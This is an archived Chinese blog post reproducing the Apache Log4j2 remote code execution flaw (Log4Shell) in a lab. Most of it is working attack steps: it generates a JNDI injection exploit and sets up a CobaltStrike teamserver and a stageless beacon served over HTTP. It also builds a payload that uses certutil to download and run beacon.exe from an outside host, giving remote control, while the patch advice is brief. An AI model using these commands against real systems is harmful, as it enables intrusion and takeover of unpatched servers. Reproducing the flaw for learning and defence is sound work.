---
title: Log4j2 RCE漏洞复现
author: droidkali
blog_name: 纯真's Blog
blog_url: https://droidkali.github.io/
source_url: https://droidkali.github.io/2021/12/30/log4j2-rce.html
published_at: '2021-12-30'
archived_at: '2026-12-29'
category: 04-vuln-research
tags:
- 网络安全
- 漏洞复现
- CobaltStrike
summary: 本文介绍了Apache Log4j2 漏洞的复现过程以及修复方案。
license: 版权归原作者所有
content_hash: sha256:85c4c7ffb0ab49c16f3f8e857cd9f64e2c91a0aefb44b1235a6d516702799271
---

> **原文标题**：Log4j2 RCE漏洞复现
> **作者 / 博客**：droidkali（[纯真's Blog](https://droidkali.github.io/)）
> **原文链接**：<https://droidkali.github.io/2021/12/30/log4j2-rce.html>
> **发布日期**：2021-12-30 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 前言

Apache Log4j2是一款优秀的Java日志记录框架。近日，阿里云安全团队向Apache官方报告了Apache Log4j2远程代码执行漏洞。由于Apache Log4j2某些功能存在递归解析功能，攻击者可直接构造恶意请求，触发远程代码执行漏洞。漏洞利用无需特殊配置，经阿里云安全团队验证， Apache Struts2，Apache Solr， Apache Druid， Apache Flink等均受影响。

![](./images/01.webp)

### 漏洞评级

| 影响产品 | 漏洞类型 | 漏洞评级 |
| --- | --- | --- |
| Apache Log4j | 远程代码执行漏洞 | 严重 |

### 漏洞复现

首先去[GitHub](https://github.com/y35uishere/apache-log4j-poc.git)下载漏洞poc代码环境，使用IDEA加载项目文件

![](./images/02.webp)

打开项目文件src/main/java/log4j
在其中添加一行代码

```
System.setProperty("com.sun.jndi.ldap.object.trustURLCodebase","true");
```

![](./images/03.webp)

接着去[GitHub](https://github.com/welk1n/JNDI-Injection-Exploit/releases)上下载*JNDI*注入工具

![](./images/04.webp)

### 生成EXP

```
java -jar JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -C "calc" -A "192.168.31.201"
```

![](./images/05.png)

将生成的EXP代码复制到漏洞POC代码中

![](./images/06.webp)

### 运行POC

点击IDEA工具栏*运行*

![](./images/07.webp)

![](./images/08.webp)

成功弹出计算器！漏洞利用成功！

### 反弹Shell上线CS

运行CobaltStrike teamserver

```
teamserver.bat 192.168.31.201 123456
```

![](./images/09.png)

打开CobaltStrike连接

新建监听器保存

![](./images/10.webp)

点击*攻击* –> *生成后门* –> *Windows可执行程序Stageless*

![](./images/11.webp)

选择生成的监听器，输出格式exe

![](./images/12.webp)

点击保存

![](./images/13.webp)

### 启动Web服务

在生成的exe payload目录执行：

```
python -m http.server 8080
```

浏览器访问验证

![](./images/14.webp)

### 构造CS上线payload

```
java -jar JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -C "certutil -urlcache -split -f http://192.168.31.201:8080/beacon.exe C:\Users\a.exe&&C:\Users\a.exe" -A "192.168.31.201"
```

将生成好的payload粘贴到POC代码中

![](./images/15.webp)

点击运行

![](./images/16.webp)

成功上线！

### 演示视频

### 漏洞缓解措施

（1）尽快升级至最新版本

<https://github.com/apache/logging-log4j2/> ;

尽快升级Apache Log4j2所有相关应用到最新的log4j-2.15.0-rc2版本

<https://github.com/apache/logging-log4j2/releases/tag/log4j-2.15.0-rc2>

(2)安装杀毒软件更新最新补丁程序

### 总结

本篇文章介绍了Apache Log4j2 远程代码执行漏洞的风险及漏洞利用过程，以简单直观的过程告知用户其危害以及防护措施。

### 相关链接

<https://mp.weixin.qq.com/s/AuBchaUvFw2pisVw6rNX5A>

<https://github.com/y35uishere/apache-log4j-poc>

<https://github.com/welk1n/JNDI-Injection-Exploit>
